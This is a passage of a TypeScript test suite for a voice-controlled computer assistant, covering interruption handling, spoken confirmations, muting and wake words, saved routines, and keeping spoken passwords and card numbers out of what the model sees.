  link.files.pdf = async () => "~/Downloads/Resume 2.pdf"; link.reply.push('file.pdf {"name":"Resume","html":"<h1>P</h1>"}\nfile.open {"path":"~/Downloads/Resume.pdf","show":true}', "Done."); await voice.handle("make a pdf of my resume and show it to me"); expect(link.did).toEqual(["show ~/Downloads/Resume 2.pdf"]);
});
test("writing happens in the app itself, unless quick drafts are chosen", async () => {
  const { system } = await import("./prompt"); expect(system("normal", [], true)).not.toContain("\nemail {"); expect(system("fast", [], true)).toContain("mail.google.com"); expect(system("normal", [], false)).toContain("\nemail {");
});

// ---- like on the phone
/** A computer that really talks for a while, and a microphone that hears everything said since it opened. */
function phone() {
  let until = 0, heard = "", opened = 0; const hear = (t: string, last = false) => { heard += (heard ? " " : "") + t; link.hear({ t: last ? "final" : "partial", text: heard }); };
  const start = link.speechStart; link.speechStart = async (l, v, o) => { heard = ""; opened++; return start(l, v, o); };
  link.speechStop = async () => { setTimeout(() => link.hear({ t: "final", text: heard }), 10); };
  link.say = (t) => { until = t ? performance.now() + 60_000 : 0; if (t) link.did.push(`say ${t}`); else if (link.did.at(-1) !== "quiet") link.did.push("quiet"); }; link.saying = async () => performance.now() < until;
  Object.assign(stage.settings, { voiceSpeak: true, voiceStay: "follow" });
  return { hear, quiet: () => { until = 0; }, opened: () => opened, forget: () => { heard = ""; } };
}
const conversation = () => { (voice as unknown as { chat: boolean }).chat = true; void link.speechSupport().then((x) => { (voice as unknown as { support: unknown }).support = x; }); };
const asks = () => { const all: { text: string; turns: number }[] = [], ask = link.ask; link.ask = async (a) => { all.push({ text: a.turns.at(-1)!.text, turns: a.turns.length }); return ask(a); }; return all; };
test("speaking over an answer stops it at once and is the next request", async () => {
  const p = phone(), all = asks(); link.reply = ["You have three meetings today. The first one is with Priya at nine.", "Moved."];
  void voice.handle("what is on today"); await until(() => voice.view.aloud && voice.view.k === "done"); await until(() => voice.view.open); expect(voice.view.say).toContain("three meetings");
  p.hear("you have three meetings today the first"); await settle(60); expect(voice.view.k).toBe("done"); expect(voice.view.aloud).toBe(true); // its own voice
  p.hear("move it to ten"); expect(voice.view.k).toBe("listening"); expect(voice.view.heard).toBe("move it to ten"); expect(voice.view.aloud).toBe(false); expect(link.did.at(-1)).toBe("quiet");
  await until(() => all.length === 2); expect(all[1]!.text).toContain("move it to ten"); expect(all[1]!.text).not.toContain("three meetings"); expect(all[1]!.text).toContain("interrupted"); expect(all[1]!.turns).toBe(3); voice.cancel();
});
test("when nobody speaks over it, it listens on by itself afterwards", async () => {
  const p = phone(), all = asks(); link.reply = ["It is nine.", "Good."]; conversation(); void voice.handle("how late is it for Marie"); await until(() => voice.view.aloud && voice.view.open);
  p.hear("it is nine"); await settle(120); expect(voice.view.k).toBe("done"); p.quiet(); await until(() => voice.view.k === "listening"); expect(p.opened()).toBe(1); expect(voice.view.say).toBe("It is nine.");
  p.hear("and in Tokyo right now"); expect(voice.view.heard).toBe("and in Tokyo right now"); await until(() => all.length === 2); expect(all[1]!.text).toContain("and in Tokyo"); expect(all[1]!.text).not.toContain("it is nine and"); voice.cancel();
});
test("a word while it still thinks goes with the request", async () => {
  const p = phone(), all = asks(); const ask = link.ask; link.ask = async (a) => { if (!all.length) { all.push({ text: a.turns.at(-1)!.text, turns: 1 }); return; } return ask(a); }; link.reply = ["Done."];
  void voice.handle("write to Priya that I am late"); await until(() => all.length === 1 && voice.view.open); p.hear("no wait write to Sam"); expect(voice.view.k).toBe("listening");
  await until(() => all.length === 2); expect(all[1]!.text).toContain("no wait write to Sam"); expect(all[1]!.text).toContain("write to Priya that I am late"); voice.cancel();
});
for (const [words, trashed] of [["yeah allow it", 1], ["no don't", 0], ["actually keep it for now", 0]] as const) test(`a question answered with: ${words}`, async () => {
    const p = phone(), all = asks(); link.did.length = 0; link.reply = ['file.trash {"path":"~/a.pdf"}', "Alright."]; void voice.handle("throw the old pdf away"); await until(() => voice.view.k === "confirm" && voice.view.open);
    expect(link.did.some((x) => x.startsWith("say Put a.pdf in the Trash"))).toBe(true); p.hear("put a.pdf in the trash"); await settle(60); expect(voice.view.k).toBe("confirm"); // it does not answer itself
    p.hear(words); expect(voice.view.k).toBe("listening"); expect(voice.view.ask).not.toBeNull(); await until(() => voice.view.ask === null); await settle(700);
    expect(link.did.filter((x) => x.startsWith("trash")).length).toBe(trashed); if (words.startsWith("actually")) expect(all.at(-1)!.text).toContain("actually keep it for now"); voice.cancel();
});
test("an unclear answer to a permission changes nothing", async () => {
  const p = phone(); stage.settings.voiceBrain = ""; link.reply = ["Hello."]; void voice.handle("tell me a joke please"); await until(() => voice.view.k === "confirm" && voice.view.open);
  p.hear("the weather is lovely today"); await until(() => voice.view.k === "confirm"); expect(stage.settings.voiceBrain).toBe(""); await until(() => voice.view.open); p.quiet(); await settle(1000); p.hear("ok use it"); await until(() => stage.settings.voiceBrain === "claude"); voice.cancel();
});
test("speaking into a job holds it and changes it, and stop ends it", async () => {
  const p = phone(), all = asks(); link.reply = ["look {}", 'keys {"combo":"a"}\nwait {"seconds":0.4}\nkeys {"combo":"b"}\nkeys {"combo":"c"}', 'keys {"combo":"d"}\nwait {"seconds":3}'];
  void voice.handle("fill in the form"); await until(() => link.did.includes("keys a 1") && voice.view.open); p.hear("use the other address"); expect(voice.view.job).toBe(true); expect(voice.view.k).toBe("listening");
  await until(() => all.length === 3); expect(all[2]!.text).toContain("The person just said: use the other address"); expect(link.did).not.toContain("keys c 1");
  await until(() => link.did.includes("keys d 1") && voice.view.open); p.forget(); p.hear("stop"); await until(() => voice.view.k === "idle");
});
test("without help from the system a film in the room does not steer a job", async () => {
  const p = phone(), start = link.speechStart; link.speechStart = async (l, v) => start(l, v, false); link.reply = ["look {}", 'keys {"combo":"a"}\nwait {"seconds":3}'];
  void voice.handle("fill in the form"); await until(() => link.did.includes("keys a 1") && voice.view.open); p.hear("I will find you wherever you go"); await settle(80); expect(voice.view.k).not.toBe("listening");
  p.forget(); p.hear("hey isle stop"); await until(() => voice.view.k === "idle");
});
test("a noise does not lose the request it interrupted", async () => {
  const p = phone(), all = asks(); const ask = link.ask; link.ask = async (a) => { if (!all.length) { all.push({ text: "", turns: 1 }); return; } return ask(a); }; link.reply = ["Here it is."];
  void voice.handle("tell me about Lisbon"); await until(() => all.length === 1 && voice.view.open); p.hear("oh hey"); expect(voice.view.k).toBe("listening"); link.hear({ t: "final", text: "" }); await until(() => all.length === 2); expect(all[1]!.text).toContain("tell me about Lisbon"); voice.cancel();
});
test("with interrupting off the microphone stays closed while it talks", async () => {
  const p = phone(); stage.settings.voiceCut = false; link.reply = ["It is nine."]; conversation(); void voice.handle("how late is it for Marie"); await until(() => voice.view.aloud); await settle(120); expect(p.opened()).toBe(0); p.quiet(); await until(() => voice.view.k === "listening"); expect(p.opened()).toBe(1); voice.cancel();
});

test("a button said by name is pressed without a model, an unknown one goes to the model, and sending still asks", async () => {
  let asked = 0; const ask = link.ask; link.ask = (a) => { asked++; return ask(a); };
  await voice.handle("click message"); expect(link.did).toContain("act press 2"); expect(asked).toBe(0);
  link.reply.push("I see no such thing."); await voice.handle("click the blue banana"); expect(asked).toBeGreaterThan(0); link.did.length = 0;
  const p = voice.handle("press send"); await until(() => voice.view.k === "confirm"); expect(link.did).not.toContain("act press 1"); voice.press("no"); await p; expect(link.did).not.toContain("act press 1"); link.ask = ask;
});
test("asking before every step", async () => {
  stage.settings.voiceAsk = true; link.reply.push("look", 'press {"n":2}', "Done."); const p = voice.handle("do the thing with the message in that app"); await until(() => voice.view.k === "confirm"); expect(voice.view.ask!.text).toBe("Press “Message”?"); voice.press("yes"); await p; expect(link.did).toContain("act press 2"); stage.settings.voiceAsk = false;
});
test("showing how: it points, says it, waits for the person and presses nothing", async () => {
  const said: string[] = []; const old = link.handSay; link.handSay = (t, stay) => { if (stay) said.push(t); }; const see = link.see; link.see = async (...a) => { const s = await see(...a); return { ...s, elements: s.elements.map((e) => ({ ...e, at: [40, 50] as [number, number] })) }; };
  link.reply.push("look", 'show {"n":2,"text":"Click here to write"}', "That is all."); await voice.handle("show me how to write a message here"); link.handSay = old; link.see = see;
  expect(said).toContain("Click here to write"); expect(link.did).toContain("show 40,50"); expect(link.did).toContain("watch"); expect(link.did.some((d) => d.startsWith("act") || d.startsWith("click"))).toBe(false);
});
test("a locked screen ends it", async () => { const was = link.locked; link.locked = async () => true; voice.key("down"); voice.key("up"); await until(() => voice.view.k !== "idle"); await new Promise((r) => setTimeout(r, 4300)); expect(voice.view.k).toBe("idle"); link.locked = was; }, 9000);
test("half a name never presses something that sends or pays", async () => {
  const read = link.read; link.read = async () => ({ ...(await read()), elements: [{ n: 1, role: "button", name: "Place order" }, { n: 2, role: "button", name: "Save draft" }] });
  link.reply.push("Which one?"); await voice.handle("click place"); expect(link.did.some((d) => d.startsWith("act"))).toBe(false); await voice.handle("click save draft"); expect(link.did).toContain("act press 2"); link.read = read;
});

// ---- the head start: asked at the first silence, used only when nothing more was said
const said = (text: string) => { link.hear({ t: "partial", text }); };
const press = async () => { voice.key("down"); await settle(20); voice.key("up"); link.hear({ t: "ready" }); };
test("the model is asked at the first silence, and nothing happens before the request is over", async () => {
  const all = asks(); link.reply = ['app {"name":"Notes"}\nHere you are.']; await press(); said("put my notes in front of me please"); await until(() => all.length === 1);
  expect(voice.view.k).toBe("listening"); await settle(250); expect(voice.view.k).toBe("listening"); expect(voice.view.say).toBe(""); expect(link.did).toEqual([]); // answered already, and still nothing done
  link.hear({ t: "final", text: "Put my notes in front of me, please." }); await until(() => link.did.length > 0); expect(link.did).toEqual(["open Notes"]); await until(() => voice.view.say === "Here you are."); expect(all.length).toBe(1); voice.cancel();
});
test("whoever goes on speaking is not acted on too early", async () => {
  const all = asks(), gone: string[] = [], cancel = link.cancel; link.cancel = (id) => { gone.push(id); cancel(id); }; link.reply = ['app {"name":"Notes"}', 'app {"name":"Mail"}'];
  await press(); said("put my notes in front"); await until(() => all.length === 1); said("put my notes in front no wait the mail program"); expect(gone.length).toBe(1);
  await until(() => all.length === 2); link.hear({ t: "final", text: "put my notes in front no wait the mail program" }); await until(() => link.did.length > 0); await settle(60); expect(link.did).toEqual(["open Mail"]); expect(all[1]!.text).toContain("the mail program"); voice.cancel();
});
test("one different word at the end asks again", async () => {
  const all = asks(); link.reply = ['app {"name":"Mail"}', 'app {"name":"Notes"}']; await press(); said("put the thing from Maya in front"); await until(() => all.length === 1);
  link.hear({ t: "final", text: "put the thing from Mia in front" }); await until(() => link.did.length > 0); await settle(60); expect(all.length).toBe(2); expect(link.did).toEqual(["open Notes"]); voice.cancel();
});
test("no head start: for a clear command, without a model, in the middle of a thought, or when it is off", async () => {
  const all = asks(); for (const t of ["make the accent red", "write an email to", "hm well"]) { await press(); said(t); await settle(420); expect(all.length).toBe(0); voice.cancel(); }
  stage.settings.voiceAhead = false; await press(); said("put my notes in front of me please"); await settle(420); expect(all.length).toBe(0); voice.cancel();
  stage.settings.voiceAhead = true; stage.settings.voiceBrain = ""; await press(); said("put my notes in front of me please"); await settle(420); expect(all.length).toBe(0); expect(voice.view.k).toBe("listening"); voice.cancel(); // nobody has agreed to a model yet
});
test("a question about the screen brings the first look along and shows no pointer", async () => {
  const got: (string | undefined)[] = [], ask = link.ask; let hands = 0; const hand = link.hand; link.hand = () => { hands++; }; link.ask = (a) => { got.push(a.turns.at(-1)!.image); expect(a.turns.at(-1)!.text).toContain("<look>"); return ask(a); };
  link.reply = ["A sample page."]; await voice.handle("what is this page about"); expect(got).toEqual(["p1"]); expect(voice.view.say).toBe("A sample page."); expect(voice.view.job).toBe(false); expect(hands).toBe(0); link.ask = ask; link.hand = hand;
});
test("without the permission it does not look by itself, and asks nothing while they speak", async () => {
  const all = asks(), was = link.sight; link.sight = async () => false; link.reply = ["It is a page."]; await press(); said("what is this page about"); await until(() => all.length === 1); expect(voice.view.k).toBe("listening"); expect(link.did).toEqual([]); link.sight = was; voice.cancel();
});
test("what it expects is there, so the job ends without another look", async () => {
  const all = asks(), read = link.read; link.reply = ['fill {"n":2,"text":"Hello"}\ndone {"say":"Filled it in","expect":"Hello"}'];
  link.read = async () => { const r = await read(); return link.did.some((x) => x.startsWith("act")) ? { ...r, elements: r.elements.map((e) => (e.n === 2 ? { ...e, value: "Hello" } : e)) } : r; };
  await voice.handle("fill in this form"); link.read = read; expect(all.length).toBe(1); expect(voice.view.say).toBe("Filled it in"); expect(link.did.filter((x) => x === "see").length).toBe(1);
});
test("what it expects is not there: it looks again instead of claiming it", async () => {
  const all = asks(); link.reply = ['press {"n":2}\ndone {"say":"All saved","expect":"Saved"}', "It did not save."]; await voice.handle("press the thing on this page"); expect(all.length).toBe(2); expect(all[1]!.text).toContain("not to be seen"); expect(voice.view.say).toBe("It did not save.");
});
test("only show me how: it draws, and never touches the app", async () => {
  stage.settings.voiceGuide = true; const all = asks(); link.reply = ['press {"n":1}', 'draw {"marks":[{"kind":"circle","n":1,"text":"Here"}]}\nPress Send.']; await voice.handle("show me how to send this"); stage.settings.voiceGuide = false;
  expect(all[0]!.text).toContain("want to be shown"); expect(link.did.filter((x) => x !== "see")).toEqual(["draw circle 1 Here"]); expect(voice.view.say).toBe("Press Send."); await voice.handle("clear it"); expect(link.did.at(-1)).toBe("wipe");
});
test("sentences are read out while the rest is still being written, each of them once", async () => {
  phone(); link.did.length = 0; stage.settings.voiceSpeak = true; link.reply = ["The first one is at nine o'clock. The second one is with Dr. Patel at ten. That is all."]; void voice.handle("read me my day"); await until(() => link.did.some((x) => x.startsWith("say"))); expect(voice.view.k).toBe("thinking");
  await until(() => voice.view.k === "done"); expect(link.did.filter((x) => /^(?:say|more) /.test(x))).toEqual(["say The first one is at nine o'clock.", "more The second one is with Dr. Patel at ten.", "more That is all."]); voice.cancel();
});
test("in a call it says nothing out loud, and a yes to somebody else is not a yes", async () => {
  const p = phone(), was = link.onCall; link.onCall = async () => true; stage.settings.voiceSpeak = true; link.did.length = 0; link.reply = ['file.trash {"path":"~/a.pdf"}', "Alright."]; void voice.handle("throw the old pdf away"); await until(() => voice.view.k === "confirm" && voice.view.open);
  expect(link.did.some((x) => x.startsWith("say"))).toBe(false); p.hear("yeah do it"); await settle(100); expect(voice.view.k).toBe("confirm"); p.hear("Isle yes"); await until(() => voice.view.ask === null); await settle(200); expect(link.did.some((x) => x.startsWith("trash"))).toBe(true); link.onCall = was; voice.cancel();
});
test("what it was asked to remember goes along, in its app only, and can be taken back", async () => {
  const { memos } = await import("./memory"), all = asks(); link.reply = ['memory.add {"text":"Signs emails with Best, Sam"}\nmemory.add {"text":"Uses dark mode","app":"Figma"}\nI will.', "Ok.", 'memory.forget {"text":"sign emails"}\nGone.'];
  await voice.handle("from now on remember a few things about me"); expect(memos().length).toBe(2); await voice.handle("tell me something nice"); expect(all.at(-1)!.text).toContain("Best, Sam"); expect(all.at(-1)!.text).not.toContain("dark mode"); await voice.handle("no longer sign them that way"); expect(memos().map((m) => m.text)).toEqual(["Uses dark mode"]);
});
test("what it says before it acts is neither read out nor part of the answer", async () => {
  phone(); link.did.length = 0; link.reply = ["I will circle it for you now.\n\ndraw {\"marks\":[{\"kind\":\"circle\",\"n\":1}]}\nIt is the blue one at the top."]; await voice.handle("where is the send button here"); expect(voice.view.say).toBe("It is the blue one at the top."); expect(link.did.filter((x) => /^(?:say|more) /.test(x))).toEqual(["say It is the blue one at the top."]); voice.cancel();
});
test("a question about the screen presses nothing, whatever the model writes", async () => {
  link.reply = ['press {"n":1}', "It is at the top."]; await voice.handle("where is the send button here"); expect(acts()).toEqual([]); expect(link.did.filter((x) => x !== "see")).toEqual([]); expect(voice.view.say).toBe("It is at the top.");
  link.reply = ['press {"n":2}', "Done."]; await voice.handle("which of these is the message field here and click it"); expect(link.did).toContain("act press 2");
});
test("a yes said aloud in the middle of a job lets it go on", async () => {
  link.reply.push('press {"n":1}', 'fill {"n":2,"text":"next"}', "Both done."); const p = voice.handle("read this chat and send my reply"); await until(() => voice.view.k === "confirm");
  voice.key("down"); await settle(30); link.hear({ t: "ready" }); link.hear({ t: "partial", text: "yes" }); await settle(400); voice.key("up"); link.hear({ t: "final", text: "yes" }); await p; expect(link.did.filter((x) => x.startsWith("act"))).toEqual(["act press 1", "act set 2 next"]);
});
test("what was done together is kept as steps, and done again with no model", async () => {
  let n = 0; const ask = link.ask; link.ask = async (a) => { n++; return ask(a); };
  await voice.handle("open Notes"); await voice.handle("scroll down"); await voice.handle("save this as my morning setup"); expect(voice.view.say).toContain("run morning setup"); expect(voice.view.say).toContain("Open Notes, scroll");
  link.did.length = 0; await voice.handle("run my morning setup"); expect(link.did).toEqual(["open Notes", "scroll 14"]); expect(voice.view.say).toBe("Morning setup: done"); expect(n).toBe(0);
  await voice.handle("delete the morning setup routine"); link.reply.push("There is none."); await voice.handle("run my morning setup"); expect(n).toBe(1); link.ask = ask;
});
test("what needed looking is kept in words, and still asks before it sends", async () => {
  link.reply.push('press {"n":1}', "Sent."); const p = voice.handle("read this chat and send my reply"); await until(() => voice.view.k === "confirm"); voice.press("yes"); await p;
  await voice.handle("save that as my daily routine"); link.reply.push('press {"n":1}', "Left it."); link.did.length = 0; const q = voice.handle("run my daily"); await until(() => voice.view.k === "confirm"); voice.press("no"); await q; expect(link.did.filter((x) => x.startsWith("act"))).toEqual([]);
});
test("the history says what was asked, done and used, and nothing when it is off", async () => {
  type E = { said: string; did: string[]; how: string; took?: { input: number; answers: number } }; const all = () => load<E[]>("voice.diary", []); clearDiary();
  await voice.handle("open Notes"); link.reply.push("Forty two."); await voice.handle("what is the meaning of life"); await settle(30); expect(all().map((e) => [e.said, e.did.join(), e.how, e.took?.answers ?? 0])).toEqual([["open Notes", "Opened Notes", "ok", 0], ["what is the meaning of life", "", "ok", 1]]); expect(all()[1]!.took!.input).toBe(4200);
  const p = voice.handle("tell me a long story about a boat"); await settle(20); voice.cancel(); await p; expect(all()[2]!.how).toBe("stopped"); stage.settings.voiceDiary = false; await voice.handle("open Notes"); expect(all().length).toBe(3);
});

// ---- acting while they speak (reflex.ts)
const sites = () => link.did.filter((x) => /^(?:url|open)/.test(x));
const speak = async (hold = true) => { voice.key("down"); await settle(hold ? 380 : 20); if (!hold) voice.key("up"); link.hear({ t: "ready" }); };
const finish = async (text: string) => { voice.key("up"); link.hear({ t: "final", text }); await until(() => voice.view.k === "done"); };
/** What the model was asked, and nothing it would have to answer slowly. */
const listenIn = () => { const all: string[] = [], ask = link.ask; link.ask = async (a) => { all.push(a.turns.at(-1)!.text); return ask(a); }; return all; };
test("it opens the first thing while the second is still being said, once, and the model gets only the rest", async () => {
  link.apps = async () => ["Notes", "Safari"]; const all = listenIn(); await voice.handle("mute"); await speak(); said("open notes"); await settle(20); expect(sites()).toEqual([]);
  said("open notes and write"); await settle(30); expect(sites()).toEqual(["open Notes"]); expect(voice.view.k).toBe("listening"); expect(voice.view.acts.length).toBe(1);
  link.reply.push("Here you go."); said("open notes and write me a poem about boats"); await settle(20); expect(voice.view.acts.length).toBe(1); await finish("Open Notes and write me a poem about boats.");
  expect(sites()).toEqual(["open Notes"]); const last = all.at(-1)!; expect(last).toContain("done already, never do it again: app"); expect(last.split("</now>")[1]!.trimStart()).toStartWith("write me a poem about boats"); expect(voice.view.say).toBe("Here you go.");
});
test("a short silence is enough for something harmless, and letting go does not do it again", async () => {
  link.apps = async () => ["Notes", "Safari"]; const all = listenIn(); await voice.handle("mute"); await speak(); said("open safari"); await settle(150); expect(sites()).toEqual([]); await settle(260); expect(sites()).toEqual(["open Safari"]);
  await finish("Open Safari."); expect(sites()).toEqual(["open Safari"]); expect(all).toEqual([]); expect(voice.view.ok).toBe(true);
});
test("they go on with the name after all: the right thing is done as well, and only that", async () => {
  link.apps = async () => ["Notes", "Notes Plus"]; await voice.handle("mute"); await speak(); said("open notes"); await settle(500); expect(sites()).toEqual([]); await settle(400); expect(sites()).toEqual(["open Notes"]); said("open notes plus"); await settle(20); await finish("open notes plus"); expect(sites()).toEqual(["open Notes", "open Notes Plus"]);
});
test("nothing early when it is typed, sent, taken back or switched off", async () => {
  link.apps = async () => ["Notes", "Safari"]; await voice.handle("mute");
  for (const t of ["type hello and open notes", "don't open notes and", "open notes no wait"]) { await speak(); said(t); await settle(420); expect(link.did.filter((x) => /^(?:type|open)/.test(x))).toEqual([]); voice.cancel(); await settle(20); }
  stage.settings.voiceEarly = false; await speak(); said("open notes and write"); await settle(420); expect(sites()).toEqual([]); voice.cancel();
});
test("Escape in the middle ends it, and the next request knows nothing of it", async () => {
  link.apps = async () => ["Notes", "Safari"]; await voice.handle("mute"); await speak(); said("open notes and scroll"); await settle(30); expect(sites()).toEqual(["open Notes"]); voice.key("escape"); expect(voice.view.k).toBe("idle");
  await voice.handle("open notes"); expect(sites()).toEqual(["open Notes", "open Notes"]);
});
test("a site and a search on it become one page, whole and in one go", async () => {
  await speak(); said("open youtube and"); await settle(100); said("open youtube and search for harbour lights"); await settle(100); expect(sites()).toEqual([]); await finish("Open YouTube and search for harbour lights."); expect(sites()).toEqual(["url https://www.youtube.com/results?search_query=harbour%20lights"]);
});
test("what fails early is left for the end", async () => {
  link.apps = async () => ["Notes", "Safari"]; await voice.handle("mute"); let n = 0; const open = link.openApp; link.openApp = async (a) => { if (!n++) throw new Error("busy"); return open(a); };
  await speak(); said("open notes and mute"); await settle(40); expect(sites()).toEqual([]); expect(voice.view.acts).toEqual([]); await finish("open notes and mute"); expect(sites()).toEqual(["open Notes"]); link.openApp = open;
});
test("in a conversation without the key it acts along as well, and finishes by itself", async () => {
  link.apps = async () => ["Notes", "Safari"]; stage.settings.voiceStay = "once"; await voice.handle("mute"); await speak(false); said("open notes and open safari"); await settle(40); expect(sites()).toEqual(["open Notes"]); await settle(420); expect(sites()).toEqual(["open Notes", "open Safari"]); await settle(500); expect(voice.view.k).not.toBe("listening"); expect(sites().length).toBe(2);
});
test("a job begins with what is clear, and never looks at the page that was there before", async () => {
  const all = listenIn(); link.reply.push("It is open."); await voice.handle("open youtube and tell me about this page"); expect(sites()).toEqual(["url https://www.youtube.com"]); expect(all[0]).not.toContain("<look>"); expect(all[0]!.trimEnd().endsWith("tell me about this page")).toBe(true);
  all.length = 0; link.reply.push("Fine."); await voice.handle("how are you today my friend"); expect(all[0]).not.toContain("done already, never"); // and the next request starts afresh
});

// ---- the microphone, off and on
const inner = () => voice as unknown as { chat: boolean; off: boolean; doze: boolean; wait(): void; unmute(): void };
const ears = () => { const p = phone(); let open = false; const start = link.speechStart, stop = link.speechCancel; link.speechStart = async (l, v, o) => { open = true; return start(l, v, o); }; link.speechCancel = async () => { open = false; return stop(); }; return { ...p, live: () => open }; };
test("muted in a conversation, nothing opens the microphone until the person does", async () => {
  const p = ears(); voice.key("tap"); await until(() => p.live()); await settle(40); p.hear("so what I wanted to tell you"); voice.press("mic"); await settle(900);
  expect(voice.view.muted).toBe(true); expect(voice.view.rest).toBe(true); expect(voice.view.heard).toBe(""); expect(p.live()).toBe(false); expect(voice.quietly).toBe(true); const n = p.opened(); await settle(400); expect(p.opened()).toBe(n);
  voice.key("mute"); await until(() => p.live()); expect(voice.view.muted).toBe(false); expect(voice.view.k).toBe("listening"); voice.cancel(); inner().off = false;
});
test("muted during a job, the job goes on and nobody listens", async () => {
  const p = ears(); link.reply = ["look {}", 'keys {"combo":"a"}\nwait {"seconds":0.5}\nkeys {"combo":"b"}', "Done."]; void voice.handle("fill in the form"); await until(() => link.did.includes("keys a 1") && voice.view.open);
  voice.key("mute"); await until(() => !p.live()); expect(voice.view.muted).toBe(true); expect(voice.view.job).toBe(true); const n = p.opened(); await until(() => link.did.includes("keys b 1")); await until(() => voice.view.k === "done"); expect(p.opened()).toBe(n); voice.cancel(); inner().off = false;
});
test("pressing the talk key while muted turns it on again", async () => {
  const p = ears(); voice.key("tap"); await until(() => p.live()); voice.press("mic"); await settle(60); expect(p.live()).toBe(false); voice.key("tap"); await until(() => p.live()); expect(voice.view.muted).toBe(false); voice.cancel();
});
test("mute yourself for ten minutes is not about the sound", async () => {
  const { muting } = await import("./session"); expect(muting("mute")).toBeNull(); expect(muting("mute the music")).toBeNull(); expect(muting("mute yourself")).toBe(0); expect(muting("mute for ten minutes")).toBe(600_000); expect(muting("turn off your microphone for an hour")).toBe(3_600_000); expect(muting("don't listen to me for five minutes")).toBe(300_000); expect(muting("turn your mic off")).toBe(0); expect(muting("turn on the mic")).toBeNull(); expect(muting("stop listening")).toBeNull();
  const p = ears(); inner().chat = true; await voice.handle("mute yourself for five minutes"); expect(voice.view.say).toContain("5 minutes"); expect(voice.view.muted).toBe(true); expect(link.did.some((x) => x.startsWith("vol"))).toBe(false); p.quiet(); await settle(300); expect(p.live()).toBe(false);
  inner().unmute(); await settle(200); voice.cancel(); inner().off = false;
});
test("waiting for its name from the start: other words go nowhere, its name begins a request", async () => {
  const p = ears(); stage.settings.voiceWake = true; const all = asks(); link.reply = ["It is nine."]; inner().wait(); await until(() => p.live()); await settle(40); expect(voice.view.waits).toBe(true); expect(voice.view.rest).toBe(true); expect(voice.quietly).toBe(true);
  p.hear("we should paint the kitchen"); await settle(60); expect(voice.view.heard).toBe(""); expect(all.length).toBe(0); await until(() => p.opened() === 2); await settle(40); p.hear("hey isle how late is it for Marie"); expect(voice.view.waits).toBe(false); await until(() => all.length === 1);
  await until(() => voice.view.k === "done"); p.quiet(); voice.cancel(); await until(() => voice.view.waits && p.live()); // and it waits again
  voice.key("mute"); await until(() => !p.live()); expect(voice.view.muted).toBe(true); await settle(500); expect(p.live()).toBe(false); stage.settings.voiceWake = false; voice.cancel(); inner().off = false;
});

// ---- something private, said aloud
const SECRET = "Hunter2!";
test("a password goes from the voice into the field and nowhere else", async () => {
  const p = phone(), all: string[] = []; stage.settings.voiceSpeak = false; const ask = link.ask; link.ask = async (a) => { all.push(JSON.stringify(a)); return ask(a); }; const starts: unknown[] = [], start = link.speechStart; link.speechStart = async (l, v, o, h) => { starts.push(h); return start(l, v, o, h); };
  const views: string[] = []; voice.onView((v) => { if (v.secret) views.push(JSON.stringify(v)); }); link.did.length = 0; link.reply = ["look {}", 'secret {"n":2,"what":"password"}\nkeys {"combo":"enter"}', "You are signed in."];
  const job = voice.handle("sign me in to github"); await until(() => voice.view.secret && voice.view.open); expect(voice.view.ask!.text).toBe("Say your password for github.com"); expect(starts.at(-1)).toBe(true);
  p.hear("capital h u n t e r two exclamation mark"); await until(() => voice.view.heard === "••••••••"); p.hear("", true); await until(() => voice.view.ask!.text.startsWith("8 characters")); expect(voice.view.heard).toBe("••••••••"); await until(() => voice.view.open); p.hear("yes", true); await job;
  expect(link.did).toContain(`private 2 github.com ${SECRET}`); expect(link.did).toContain("keys enter 1"); // no needless question before Enter
  expect(all.length).toBe(3); expect(all.join().toLowerCase()).not.toContain("hunter2"); expect(all.join()).not.toContain("exclamation"); expect(views.join().toLowerCase()).not.toContain("hunter2"); expect(JSON.stringify([...kept]).toLowerCase()).not.toContain("hunter2"); expect(all[2]).toContain("Filled in the password"); voice.cancel();
});
test("cancel, stop, and a computer that cannot hear privately", async () => {
  const p = phone(); stage.settings.voiceSpeak = false; link.did.length = 0; link.reply = ["look {}", 'secret {"n":2,"what":"password"}', "Alright."]; const a = voice.handle("sign me in to github"); await until(() => voice.view.secret && voice.view.open); p.hear("a b c", true); await until(() => voice.view.ask!.text.startsWith("3 ") && voice.view.open); p.hear("cancel", true); await a; expect(link.did.some((x) => x.startsWith("private"))).toBe(false);
  link.reply = ["look {}", 'secret {"n":2,"what":"password"}', "never"]; const b = voice.handle("sign me in to gitlab"); await until(() => voice.view.secret && voice.view.open); voice.key("escape"); await b; expect(voice.view.k).toBe("idle"); p.hear("a b c", true); await settle(50); expect(voice.view.k).toBe("idle");
  link.speechSupport = async () => ({ available: true, onDevice: false, permission: "granted", hint: "" }); const all = asks(); link.reply = ["look {}", 'secret {"n":2,"what":"password"}', "You need to use the saved one."]; await voice.handle("sign me in to gitea"); expect(all.at(-1)!.text).toContain("cannot hear it without sending"); expect(link.did.some((x) => x.startsWith("private"))).toBe(false); voice.cancel();
});
test("a card number that stays readable on the page is not shown to the model", async () => {
  const p = phone(); stage.settings.voiceSpeak = false; let there = false; link.privateSpot = async () => ({ app: "Safari", title: "Shop", site: "shop.example", name: "Card number", secure: false }); const fill = link.privateFill; link.privateFill = async (n, s, t) => { there = true; return fill(n, s, t); };
  const see = link.see; link.see = async (...a) => { const x = await see(...a); return there ? { ...x, elements: [...x.elements, { n: 3, role: "field", name: "Card number", value: "4242 4242 4242 4242" }] } : x; };
  const all: { text: string; image?: string }[] = [], ask = link.ask; link.ask = async (a) => { all.push(a.turns.at(-1)!); return ask(a); }; link.reply = ["look {}", 'secret {"n":3,"what":"card number"}', "It is in."]; const job = voice.handle("fill in my card in the shop"); await until(() => voice.view.secret && voice.view.open); p.hear("4242 4242 4242 4242", true); await until(() => voice.view.ask!.text.startsWith("16 ") && voice.view.open); voice.press("yes"); await job;
  expect(link.did).toContain("private 3 shop.example 4242424242424242"); expect(all.at(-1)!.text).not.toContain("4242"); expect(all.at(-1)!.text).toContain("(filled in)"); expect(all.at(-1)!.image).toBeFalsy(); (voice as unknown as { veils: unknown[] }).veils = []; voice.cancel();
});
test("called by name and nothing asked yet: it listens, and no model is asked", async () => { const p = ears(), all = asks(); stage.settings.voiceSpeak = false; voice.key("tap"); await until(() => p.live()); await settle(40); const n = p.opened(); p.hear("hey isle", true); await until(() => p.opened() > n); expect(voice.view.k).toBe("listening"); expect(all.length).toBe(0); voice.cancel(); });
test("numbers on the screen: shown, pressed without a model, and gone when told", async () => {
